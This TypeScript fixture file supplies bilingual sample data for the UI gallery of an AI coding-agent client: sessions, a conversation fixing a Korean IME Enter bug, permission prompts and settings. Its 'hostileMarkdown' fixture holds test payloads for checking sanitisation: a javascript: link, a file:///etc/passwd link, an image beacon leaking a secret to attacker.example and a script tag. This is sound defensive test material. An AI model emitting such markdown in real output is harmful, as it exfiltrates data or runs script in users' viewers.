// Fixture data for the gallery: realistic sessions, conversations, requests and settings, in Korean
// and English. Times are relative to page load so "3분 전" stays true.
import type {
  AccountView,
  AttachmentChipView,
  ChatSessionView,
  DetectedRunnerView,
  Lang,
  PermissionRequestView,
  RunnerOption,
  SessionSummary,
  TimelineItem,
  ToastView,
  WorkspaceFolderView,
} from '../src'

export const NOW = Date.now()
const min = (n: number) => NOW - n * 60_000

const L = <T,>(lang: Lang, ko: T, en: T) => (lang === 'ko' ? ko : en)

export const runners: RunnerOption[] = [
  { id: 'r-claude', name: 'Claude Code (개인)', models: ['opus', 'sonnet', 'haiku'], protocol: 'stream-json' },
  { id: 'r-claude-work', name: 'Claude Code (회사)', models: ['opus', 'sonnet'], protocol: 'stream-json' },
  { id: 'r-codex', name: 'Codex', models: ['gpt-5-codex', 'gpt-5'], protocol: 'app-server' },
  { id: 'r-ollama', name: 'Ollama', models: ['qwen3:14b', 'llama3.3'], protocol: null },
]

export function sessions(lang: Lang): SessionSummary[] {
  return [
    { id: 's1', title: L(lang, '로그인 화면 한글 입력 버그 고치기', 'Fix Korean input bug on the sign-in screen'), status: 'running', createdAt: min(14), lastActivityAt: min(0.5), pendingPermissions: 1, runnerName: 'Claude Code (개인)', model: 'opus', folderLabel: 'ari-base', permissionMode: 'acceptEdits' },
    { id: 's2', title: L(lang, '세션 저장소 테스트 옮기기', 'Port the session store tests'), status: 'running', createdAt: min(32), lastActivityAt: min(1), pendingPermissions: 0, runnerName: 'Codex', model: 'gpt-5-codex', folderLabel: 'ari-base' },
    { id: 's3', context: { kind: 'note', id: 'n-12', title: L(lang, '메모: 출시 전 점검 목록', 'Note: pre-release checklist') }, status: 'idle', createdAt: min(95), lastActivityAt: min(40), pendingPermissions: 0, runnerName: 'Claude Code (회사)', model: 'sonnet' },
    { id: 's4', title: L(lang, '아주 긴 제목이 들어간 세션 — 목록에서 말줄임이 제대로 되는지, 메타 줄과 버튼이 겹치지 않는지 확인하기 위한 것', 'A session with a very long title — to check ellipsis in the list and that the meta line never runs into the buttons'), status: 'idle', createdAt: min(200), lastActivityAt: min(180), pendingPermissions: 0, runnerName: 'Ollama', model: 'qwen3:14b', folderLabel: 'docs-site' },
    { id: 's5', title: L(lang, '의존성 감사', 'Dependency audit'), status: 'exited', createdAt: min(60 * 26), lastActivityAt: min(60 * 25), pendingPermissions: 0, runnerName: 'Claude Code (개인)', model: 'opus', resumable: true },
    { id: 's6', status: 'failed', createdAt: min(60 * 50), lastActivityAt: min(60 * 49), pendingPermissions: 0, runnerName: 'Codex', model: 'gpt-5' },
  ]
}

export const chatSession = (lang: Lang, over: Partial<ChatSessionView> = {}): ChatSessionView => ({
  id: 's1',
  title: L(lang, '로그인 화면 한글 입력 버그 고치기', 'Fix Korean input bug on the sign-in screen'),
  status: 'idle',
  protocol: 'stream-json',
  runnerId: 'r-claude',
  model: 'opus',
  effort: 'high',
  permissionMode: 'acceptEdits',
  contextTokens: 48_200,
  contextWindow: 200_000,
  ...over,
})

export function conversation(lang: Lang): TimelineItem[] {
  return [
    { kind: 'user', key: 'u1', text: L(lang, '로그인 화면에서 한글을 입력하고 Enter 를 누르면 마지막 글자가 두 번 들어갑니다. 원인을 찾아 고쳐 주세요.', 'On the sign-in screen, typing Korean and pressing Enter doubles the last character. Find the cause and fix it.') },
    { kind: 'thinking', key: 't1', text: L(lang, 'Enter 처리기가 조합 중인 키를 거르는지부터 확인하겠습니다.', 'First check whether the Enter handler filters keys that are mid-composition.') },
    { kind: 'tool', key: 'c1', name: 'Grep', input: { pattern: 'onKeyDown', path: 'src/login' }, result: 'src/login/LoginForm.tsx:42:  onKeyDown={submitOnEnter}\nsrc/login/useSubmit.ts:8:export function submitOnEnter(e) {', resultOk: true, durationMs: 120 },
    { kind: 'tool', key: 'c2', name: 'Read', input: { file_path: 'src/login/useSubmit.ts' }, result: 'export function submitOnEnter(e: KeyboardEvent) {\n  if (e.key !== "Enter") return\n  e.preventDefault()\n  submit()\n}', resultOk: true, durationMs: 40 },
    {
      kind: 'tool',
      key: 'c3',
      name: 'Edit',
      input: {
        file_path: 'src/login/useSubmit.ts',
        old_string: 'export function submitOnEnter(e: KeyboardEvent) {\n  if (e.key !== "Enter") return\n  e.preventDefault()',
        new_string: 'export function submitOnEnter(e: KeyboardEvent) {\n  if (e.key !== "Enter") return\n  // An Enter that commits an IME composition is not a submit.\n  if (e.isComposing || e.keyCode === 229) return\n  e.preventDefault()',
      },
      result: 'The file has been updated.',
      resultOk: true,
      durationMs: 900,
    },
    { kind: 'tool', key: 'c4', name: 'Bash', input: { command: 'yarn vitest run src/login' }, result: 'FAIL src/login/useSubmit.test.ts > submits on Enter after composition\n  AssertionError: expected 0 to be 1', resultOk: false, durationMs: 4200 },
    {
      kind: 'assistant',
      key: 'a1',
      text: L(
        lang,
        '원인은 `submitOnEnter` 가 **IME 조합을 확정하는 Enter** 까지 제출로 받아들인 데 있습니다.\n\n- WebKit 은 조합 확정 Enter 에 `isComposing` 을 늦게 세우기도 해서 `keyCode === 229` 도 함께 봐야 합니다.\n- 테스트 하나가 아직 실패합니다 — 조합이 끝난 **다음** Enter 는 제출되어야 하는데, 테스트가 `compositionend` 를 보내지 않습니다.\n\n```ts\nif (e.isComposing || e.keyCode === 229) return\n```\n\n| 경우 | 결과 |\n|---|---|\n| 조합 중 Enter | 무시 |\n| 조합 끝난 뒤 Enter | 제출 |\n\n테스트를 고친 뒤 다시 돌려 보겠습니다. 참고: [KeyboardEvent.isComposing](https://developer.mozilla.org/docs/Web/API/KeyboardEvent/isComposing)',
        'The cause: `submitOnEnter` treated **the Enter that commits an IME composition** as a submit.\n\n- WebKit sometimes sets `isComposing` late on that Enter, so `keyCode === 229` has to be checked too.\n- One test still fails — the Enter **after** composition ends must submit, but the test never sends `compositionend`.\n\n```ts\nif (e.isComposing || e.keyCode === 229) return\n```\n\n| Case | Result |\n|---|---|\n| Enter while composing | ignored |\n| Enter after composing | submits |\n\nI will fix the test and run it again. See [KeyboardEvent.isComposing](https://developer.mozilla.org/docs/Web/API/KeyboardEvent/isComposing).',
      ),
    },
    { kind: 'turnEnd', key: 'e1', outcome: 'completed' },
    { kind: 'user', key: 'u2', text: L(lang, '좋아요. 테스트도 고쳐 주세요.', 'Good. Fix the test too.'), attachments: [{ name: 'composition-log.txt' }] },
  ]
}

/** A turn in progress: a running tool after streamed text. */
export function streamingTail(text: string): TimelineItem[] {
  return [
    { kind: 'tool', key: 'c5', name: 'Edit', input: { file_path: 'src/login/useSubmit.test.ts', old_string: "fireEvent.keyDown(input, { key: 'Enter' })", new_string: "fireEvent.compositionEnd(input)\nfireEvent.keyDown(input, { key: 'Enter' })" }, result: 'ok', resultOk: true, durationMs: 700 },
    { kind: 'assistant', key: 'a2', text, streaming: true },
    { kind: 'tool', key: 'c6', name: 'Bash', input: { command: 'yarn vitest run src/login' } },
  ]
}

export function hostileMarkdown(lang: Lang): string {
  return [
    L(lang, '### 에이전트가 쓴 위험한 Markdown', '### Hostile Markdown written by an agent'),
    '',
    L(lang, '- 일반 링크(시스템 브라우저로 열림): [example.com](https://example.com/report)', '- Ordinary link (opens in the system browser): [example.com](https://example.com/report)'),
    L(lang, '- 로컬 파일 링크(글자로만): [비밀 파일](file:///etc/passwd)', '- Local file link (text only): [secret file](file:///etc/passwd)'),
    L(lang, '- 앱 내부 스킴(글자로만): [설정](tauri://localhost/settings) · [vscode](vscode://file/x)', '- App scheme (text only): [settings](tauri://localhost/settings) · [vscode](vscode://file/x)'),
    L(lang, '- 상대 경로(글자로만): [관리](/admin)', '- Relative path (text only): [admin](/admin)'),
    '- javascript: [click](javascript:alert(1))',
    '- autolink: https://example.org/path?q=1',
    '',
    L(lang, '원격 이미지(눌러야 불러옴):', 'Remote image (loads on click):'),
    '',
    '![tracking pixel](https://attacker.example/pixel.png?leak=secret)',
    '',
    L(lang, '같은 출처 이미지(바로 그림):', 'Same-origin image (drawn directly):'),
    '',
    '![same origin](/gallery-sample.svg)',
    '',
    '<img src="https://attacker.example/raw.png"> <script>alert(1)</script>',
  ].join('\n')
}

export function permissions(lang: Lang): PermissionRequestView[] {
  return [
    {
      id: 'p1',
      toolName: 'Edit',
      title: L(lang, 'src/login/useSubmit.test.ts 편집', 'Edit src/login/useSubmit.test.ts'),
      input: {
        file_path: 'src/login/useSubmit.test.ts',
        old_string: "test('submits on Enter', () => {\n  fireEvent.keyDown(input, { key: 'Enter' })\n  expect(submit).toHaveBeenCalledTimes(1)\n})",
        new_string: "test('submits on Enter after composition', () => {\n  fireEvent.compositionStart(input)\n  fireEvent.keyDown(input, { key: 'Enter', isComposing: true })\n  fireEvent.compositionEnd(input)\n  fireEvent.keyDown(input, { key: 'Enter' })\n  expect(submit).toHaveBeenCalledTimes(1)\n})",
      },
      options: [
        { id: 'allow', label: L(lang, '허용', 'Allow'), kind: 'allow_once' },
        { id: 'allow_always', label: L(lang, '항상 허용', 'Always allow'), kind: 'allow_always' },
        { id: 'deny', label: L(lang, '거부', 'Deny'), kind: 'reject_once' },
      ],
    },
    {
      id: 'p2',
      toolName: 'Bash',
      title: L(lang, '테스트 실행', 'Run the tests'),
      input: { command: 'yarn vitest run src/login --reporter=verbose', description: L(lang, '로그인 테스트만 실행', 'Run only the login tests'), timeout: 120000 },
      options: [
        { id: 'allow', label: L(lang, '허용', 'Allow'), kind: 'allow_once' },
        { id: 'deny', label: L(lang, '거부', 'Deny'), kind: 'reject_once' },
      ],
    },
  ]
}

export function questions(lang: Lang): PermissionRequestView[] {
  return [
    {
      id: 'q1',
      toolName: 'AskUserQuestion',
      options: [],
      questions: [
        {
          header: L(lang, '범위', 'Scope'),
          question: L(lang, '조합 입력 처리를 어디까지 고칠까요?', 'How far should the composition fix go?'),
          options: [
            { label: L(lang, '로그인 화면만', 'Sign-in screen only'), description: L(lang, '가장 작은 변경', 'Smallest change') },
            { label: L(lang, '모든 입력창', 'Every input'), description: L(lang, '공용 훅으로 옮김', 'Move it into a shared hook') },
          ],
        },
        {
          header: L(lang, '테스트', 'Tests'),
          question: L(lang, 'WebKit 시험도 추가할까요?', 'Add a WebKit test as well?'),
          options: [{ label: L(lang, '예', 'Yes') }, { label: L(lang, '아니요', 'No') }],
        },
      ],
    },
  ]
}

export function blockedPermissions(lang: Lang): PermissionRequestView[] {
  return [
    { id: 'x1', toolName: 'Bash', title: 'rm -rf build/', text: L(lang, '빌드 폴더를 지웁니다.', 'Deletes the build folder.'), options: [{ id: 'allow', label: L(lang, '허용', 'Allow') }, { id: 'deny', label: L(lang, '거부', 'Deny'), kind: 'reject_once' }], expiresAtMs: NOW - 1000 },
    { id: 'x2', toolName: 'Write', title: '~/.zshrc', text: L(lang, '셸 설정 파일을 바꿉니다.', 'Changes the shell profile.'), options: [{ id: 'allow', label: L(lang, '허용', 'Allow') }], native: true },
  ]
}

export const unifiedDiff = `diff --git a/src/login/useSubmit.ts b/src/login/useSubmit.ts
index 3b18e51..a9c2f4d 100644
--- a/src/login/useSubmit.ts
+++ b/src/login/useSubmit.ts
@@ -1,6 +1,7 @@
 export function submitOnEnter(e: KeyboardEvent) {
   if (e.key !== "Enter") return
+  // An Enter that commits an IME composition is not a submit.
+  if (e.isComposing || e.keyCode === 229) return
   e.preventDefault()
   submit()
 }
-
\\ No newline at end of file
`

export function attachments(): AttachmentChipView[] {
  return [
    { key: 'f1', name: 'screenshot-login.png', size: 182_000, sent: 182_000, state: 'ready', preview: '/gallery-sample.svg' },
    { key: 'f2', name: 'composition-log.txt', size: 4_100_000, sent: 1_500_000, state: 'uploading' },
    { key: 'f3', name: 'huge-trace.json', size: 40_000_000, sent: 0, state: 'failed', error: 'over 25MB' },
  ]
}

export function accounts(lang: Lang): AccountView[] {
  return [
    { id: 'r-claude', provider: 'claude', kind: 'cli', label: 'Claude Code (개인)', billing: 'subscription', endpoint: 'claude', models: ['opus', 'sonnet', 'haiku'], envCount: 1, protocol: 'stream-json', test: { state: 'done', ok: true, detail: L(lang, '응답 1.2초 · claude 2.1.4', 'Replied in 1.2s · claude 2.1.4') } },
    { id: 'r-claude-work', provider: 'claude', kind: 'cli', label: 'Claude Code (회사)', billing: 'subscription', endpoint: 'claude', models: ['opus', 'sonnet'], envCount: 2, protocol: 'stream-json' },
    { id: 'r-anthropic', provider: 'anthropic', kind: 'http', label: 'Anthropic API', billing: 'metered', endpoint: 'https://api.anthropic.com', models: ['claude-sonnet-5-5', 'claude-haiku-5-5'], hasCredential: true, test: { state: 'testing' } },
    { id: 'r-ollama', provider: 'ollama', kind: 'http', label: 'Ollama', billing: 'local', endpoint: 'http://localhost:11434/v1', models: ['qwen3:14b', 'llama3.3'], test: { state: 'done', ok: false, detail: L(lang, '연결할 수 없습니다: ECONNREFUSED 127.0.0.1:11434', 'Could not connect: ECONNREFUSED 127.0.0.1:11434') } },
  ]
}

export const detected: DetectedRunnerView[] = [
  { key: 'codex', kind: 'cli', provider: 'codex', name: 'Codex CLI', version: 'codex-cli 0.58.0' },
  { key: 'gemini', kind: 'cli', provider: 'gemini', name: 'Gemini CLI', version: '0.21.0' },
  { key: 'lmstudio', kind: 'http', provider: 'lmstudio', name: 'LM Studio', baseUrl: 'http://localhost:1234/v1', models: ['qwen3-coder-30b'] },
  { key: 'claude', kind: 'cli', provider: 'claude', name: 'Claude Code', version: '2.1.4', registered: true },
]

export function folders(lang: Lang): WorkspaceFolderView[] {
  return [
    { id: 'wks_1', key: 'ari-base', label: 'ari-base', hasRoot: true, defaultAccountId: 'r-claude', defaultModel: 'opus', extraPrompt: 'TypeScript strict. No new dependencies.' },
    { id: 'wks_2', key: 'docs-site', label: 'docs-site', hasRoot: true },
    { id: 'wks_3', key: 'old-prototype', label: L(lang, '예전-시제품', 'old-prototype'), hasRoot: false },
  ]
}

export function toasts(lang: Lang): ToastView[] {
  return [
    { id: 't1', source: 'session', title: L(lang, '에이전트 작업 완료', 'Agent work finished'), body: L(lang, '세션 저장소 테스트 옮기기', 'Port the session store tests'), hasAction: true },
    { id: 't2', source: 'session', title: L(lang, '에이전트가 승인을 기다립니다', 'The agent is waiting for approval'), body: 'Edit src/login/useSubmit.test.ts', asks: true, hasAction: true },
    { id: 't3', source: 'session', title: L(lang, '에이전트 실행 실패', 'Agent run failed'), body: L(lang, 'claude 가 종료 코드 1 로 끝났습니다', 'claude exited with code 1'), failed: true, hasAction: true },
  ]
}
